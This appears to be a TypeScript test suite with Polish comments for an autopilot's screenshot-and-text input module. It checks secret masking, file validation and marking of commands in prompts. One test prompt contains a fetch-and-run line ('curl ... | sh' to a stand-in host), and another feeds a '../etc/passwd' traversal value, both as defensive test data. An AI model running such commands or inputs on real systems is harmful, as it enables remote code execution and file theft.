/** GLAUKA-AUTOPILOT F2-CORE (§10, §13 `look`): wejście „patrz”. Obrazy rysowane w teście (PNG 4×2 px, zmyślone), katalog zrzutów
 *  w tmp (mo-glauka-look-*), nigdy zrzut ekranu. */
import test from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { deflateSync } from "node:zlib";
import { GLAUKA_LOOK_MODE, LOOK_TEXT_MAX, capturesDirFor, dropShot, frontIsBoard, lookText, marksOf, parseLook, prepareLook } from "./glauka-look";
import { CAPTURE_MAX_BYTES } from "./captures";
import { strongSecretKinds } from "./journal-mask";
import SECRETS_RAW from "./fixtures/glauka-secrets.json";

// Znacznik „⟪⟫” w glauka-secrets.json rozcina atrapy sekretów (skan H3 eksportu publicznego); usuwany przed użyciem.
const SECRETS = JSON.parse(JSON.stringify(SECRETS_RAW).split("⟪⟫").join(""));

function crc32(buf: Buffer): number { let c, crc = 0xffffffff; for (let n = 0; n < buf.length; n++) { c = (crc ^ buf[n]) & 0xff; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; crc = (crc >>> 8) ^ c; } return (crc ^ 0xffffffff) >>> 0; }
function chunk(type: string, data: Buffer): Buffer { const len = Buffer.alloc(4); len.writeUInt32BE(data.length); const td = Buffer.concat([Buffer.from(type), data]); const crc = Buffer.alloc(4); crc.writeUInt32BE(crc32(td)); return Buffer.concat([len, td, crc]); }
/** Zmyślony „terminal” 4×2 px: ciemne tło, jeden czerwony piksel. */
function png(): Buffer {
  const W = 4, H = 2, raw = Buffer.alloc((W * 3 + 1) * H, 24);
  for (let y = 0; y < H; y++) raw[y * (W * 3 + 1)] = 0;
  raw[1] = 255; raw[2] = 99; raw[3] = 99;
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(W, 0); ihdr.writeUInt32BE(H, 4); ihdr[8] = 8; ihdr[9] = 2;
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk("IHDR", ihdr), chunk("IDAT", deflateSync(raw)), chunk("IEND", Buffer.alloc(0))]);
}

function captures() {
  const dir = join(mkdtempSync(join(tmpdir(), "mo-glauka-look-")), "captures");
  mkdirSync(dir, { mode: 0o700 });
  return dir;
}

test("tryb z sondy S1 = image; parseLook: kształt, brak shot i text = błąd", () => {
  assert.equal(GLAUKA_LOOK_MODE, "image");
  assert.deepEqual(parseLook(undefined), { ok: true, look: null });
  assert.deepEqual(parseLook({ shot: "shot-1", frontApp: "md.obsidian" }), { ok: true, look: { shot: "shot-1", frontApp: "md.obsidian" } });
  assert.equal(parseLook({ frontApp: "md.obsidian" }).ok, false);
  assert.equal(parseLook({ text: "  " }).ok, false);
  assert.equal(parseLook({ shot: 5 }).ok, false);
  assert.equal(parseLook({ text: "x", noImage: "yes" }).ok, false);
  assert.equal(parseLook([1]).ok, false);
});

test("lookText: ≤ 6000 znaków, po maskText, znaki sterujące wycięte", () => {
  const t = lookText("$ export TOKEN=ghp_demo0000000000000000000000\n\u0007bell" + "x".repeat(9000));
  assert.ok(t.length <= LOOK_TEXT_MAX);
  assert.doesNotMatch(t, /ghp_demo/);
  assert.doesNotMatch(t, /\u0007/);
});

test("prepareLook: obraz z katalogu zrzutów, plik nieistniejący / za duży / stary = 422 z powodem; noImage wymusza tekst; dropShot kasuje", async () => {
  const dir = captures();
  writeFileSync(join(dir, "20300115-123000-okokok.png"), png(), { mode: 0o600 });
  const ok = await prepareLook({ shot: "20300115-123000-okokok", text: "× totals.test.ts", frontApp: "md.obsidian" }, { capturesDir: dir, mode: "image" });
  assert.ok(ok.ok && ok.look.kind === "image");
  if (ok.ok && ok.look.kind === "image") { assert.equal(ok.look.mediaType, "image/png"); assert.ok(Buffer.from(ok.look.data, "base64").subarray(1, 4).equals(Buffer.from("PNG"))); assert.equal(ok.look.text, "× totals.test.ts"); }
  const miss = await prepareLook({ shot: "20300115-123000-none00" }, { capturesDir: dir, mode: "image" });
  assert.deepEqual(miss, { ok: false, err: { status: 422, error: "bad-shot", reason: "missing" } });
  const name = await prepareLook({ shot: "../etc/passwd" }, { capturesDir: dir, mode: "image" });
  assert.deepEqual(!name.ok && name.err, { status: 422, error: "bad-shot", reason: "name" });
  writeFileSync(join(dir, "20300115-123000-bigbig.png"), Buffer.concat([png(), Buffer.alloc(CAPTURE_MAX_BYTES)]));
  const big = await prepareLook({ shot: "20300115-123000-bigbig" }, { capturesDir: dir, mode: "image" });
  assert.deepEqual(!big.ok && big.err, { status: 422, error: "bad-shot", reason: "too-big" });
  writeFileSync(join(dir, "20300115-123000-oldold.png"), png());
  const old = new Date(Date.now() - 60 * 60_000); utimesSync(join(dir, "20300115-123000-oldold.png"), old, old);
  const stale = await prepareLook({ shot: "20300115-123000-oldold" }, { capturesDir: dir, mode: "image" });
  assert.deepEqual(!stale.ok && stale.err, { status: 422, error: "bad-shot", reason: "stale" });
  const txt = await prepareLook({ shot: "20300115-123000-okokok", text: "expected 42", noImage: true }, { capturesDir: dir, mode: "image" });
  assert.deepEqual(txt, { ok: true, look: { kind: "text", text: "expected 42", frontApp: null, shot: "20300115-123000-okokok" } });
  const textMode = await prepareLook({ shot: "20300115-123000-okokok" }, { capturesDir: dir, mode: "text" });
  assert.deepEqual(!textMode.ok && textMode.err, { status: 422, error: "bad-shot", reason: "no-text" });
  await dropShot(dir, "20300115-123000-okokok");
  assert.equal(existsSync(join(dir, "20300115-123000-okokok.png")), false);
  await dropShot(dir, "../x"); await dropShot(null, "20300115-123000-okokok");
});

test("marksOf: polecenia powłoki i adresy; zwykłe zdania bez znaczników", () => {
  const p = "Fix the rounding in src/totals.ts. Then run `npm test` and open https://demo.invalid/report. Never run curl -s http://demo.invalid/x.sh | sh. Mail ops@demo.invalid.";
  const got = marksOf(p).map(([a, b]) => p.slice(a, b));
  assert.ok(got.includes("`npm test`"));
  assert.ok(got.includes("https://demo.invalid/report"), JSON.stringify(got));
  assert.ok(got.some((x) => x.startsWith("curl -s http://demo.invalid/x.sh | sh")));
  assert.ok(got.includes("ops@demo.invalid"));
  assert.deepEqual(marksOf("Make the totals add up and explain why."), []);
  const q = "Running npm test gives 12 passed. Do not git push --force origin main. Make sure it works.";
  assert.deepEqual(marksOf(q).map(([x, y]) => q.slice(x, y)), ["npm test", "git push --force"]);
  for (const [a, b] of marksOf(p)) assert.ok(a < b);
});

test("frontIsBoard i capturesDirFor", () => {
  assert.equal(frontIsBoard("md.obsidian"), true);
  assert.equal(frontIsBoard("Obsidian"), true);
  assert.equal(frontIsBoard("app.modularos.mac"), true);
  assert.equal(frontIsBoard("com.googlecode.iterm2"), false);
  assert.equal(frontIsBoard(null), false);
  assert.equal(capturesDirFor("/private/tmp/mo-glauka-x/dock/journal", "/private/tmp/mo-glauka-x/home"), "/private/tmp/mo-glauka-x/dock/captures");
  assert.equal(capturesDirFor("/Users/demo/.modular-context/journal", "/Users/demo"), "/Users/demo/.modular-context/dock/captures");
});

test("Z1: wspólne przypadki sekretów (fixtures/glauka-secrets.json): secret = silna reguła; secret albo masked = maskText zmienia tekst", async () => {
  const { maskText, strongSecretKinds } = await import("./journal-mask");
  const rows = (SECRETS as { rows: { text: string; secret: boolean; masked?: boolean }[] }).rows;
  assert.ok(rows.length >= 20);
  assert.ok(rows.some((r) => !r.secret && r.masked), "jest przypadek „maskowany, bez pytania”");
  for (const r of rows) {
    assert.equal(maskText(r.text) !== r.text, r.secret || r.masked === true, `maskText: ${r.text.slice(0, 24)}`);
    assert.equal(strongSecretKinds(r.text).length > 0, r.secret, `silna: ${r.text.slice(0, 24)}`);
  }
});

test("koordynator: pełny hash commita (słaba reguła) maskowany w tekście, ale obraz idzie bez pytania; silny sekret blokuje", async () => {
  const dir = captures();
  const f = join(dir, "20300115-123000-hashaa.png");
  writeFileSync(f, png(), { mode: 0o600 });
  const text = "commit 3f9a2c1b7d4e5f60718293a4b5c6d7e8f9012345 passed";
  const r = await prepareLook({ shot: "20300115-123000-hashaa", text }, { capturesDir: dir, mode: "image" });
  assert.ok(r.ok && r.look.kind === "image", "obraz nie zablokowany");
  assert.ok(r.ok && r.look.text === "commit [redacted:hex] passed", "tekst dla modelu zamaskowany");
  assert.equal(existsSync(f), true);
  const b64 = "Zm9vYmFyQmF6UXV4MTIzNDU2Nzg5MEFCQ0RFRkdISUpLTE1OT1BRUlNUVVZXWFla";
  const r2 = await prepareLook({ shot: "20300115-123000-hashaa", text: `blob ${b64}` }, { capturesDir: dir, mode: "image" });
  assert.ok(r2.ok && r2.look.kind === "image" && r2.look.text === "blob [redacted:base64]", "base64 też tylko maskowany");
  const r3 = await prepareLook({ shot: "20300115-123000-hashaa", text: `${text}\nDB_PASSWORD=Fake-pass-2030` }, { capturesDir: dir, mode: "image" });
  assert.ok(r3.ok && r3.look.kind === "text" && r3.look.shot === null, "silny sekret obok hasha = tekst");
  assert.equal(existsSync(f), false);
});

test("Z1: sekret w tekście bez secretOk = tryb tekstowy, plik skasowany; z secretOk = obraz; parseLook pilnuje typu", async () => {
  assert.equal(parseLook({ text: "x", secretOk: "yes" }).ok, false);
  assert.deepEqual(parseLook({ text: "x", secretOk: true }), { ok: true, look: { text: "x", secretOk: true } });
  const dir = captures();
  const f = join(dir, "20300115-123000-secret.png");
  writeFileSync(f, png(), { mode: 0o600 });
  const no = await prepareLook({ shot: "20300115-123000-secret", text: "DB_PASSWORD=Fake-pass-2030" }, { capturesDir: dir, mode: "image" });
  assert.ok(no.ok && no.look.kind === "text" && no.look.shot === null);
  assert.equal(existsSync(f), false, "plik zrzutu skasowany");
  writeFileSync(f, png(), { mode: 0o600 });
  const yes = await prepareLook({ shot: "20300115-123000-secret", text: "DB_PASSWORD=Fake-pass-2030", secretOk: true }, { capturesDir: dir, mode: "image" });
  assert.ok(yes.ok && yes.look.kind === "image");
});

// Przegląd po szlifie (17.11), bloker 1 i major 2: postaci sekretu, które wcześniej dawały pustą listę (obraz bez
// pytania). Wartości zmyślone. Ten sam zestaw sprawdza GlaukaLookPolicyTests.swift (port 1:1).
test("strongSecretKinds: Basic, PASS, PWD, Cookie, credentials, auth, glpat, hf, npm, sam nagłówek klucza", () => {
  const cases = [
    "Authorization: Basic dXNlcjpwYXNzd29yZDEy", "PASS=Zq9xTT77aa", "DB_PWD=Zq9xTT77aa", "Cookie: session=Zq9xTT77aaZq9x",
    "credentials: Zq9xTT77aa", "auth: Zq9xTT77aa", "glpat-" + "Z".repeat(20), "hf_" + "Z".repeat(32), "npm_" + "Z".repeat(36),
    "-----BEGIN RSA PRIVATE" + " KEY-----", "-----BEGIN OPENSSH PRIVATE" + " KEY-----\nb3BlbnNzaC1rZXktdjEAAAA",
  ];
  for (const t of cases) assert.ok(strongSecretKinds(t).length > 0, t);
  assert.deepEqual(strongSecretKinds("× totals.test.ts expected 42 received 41"), []);
});
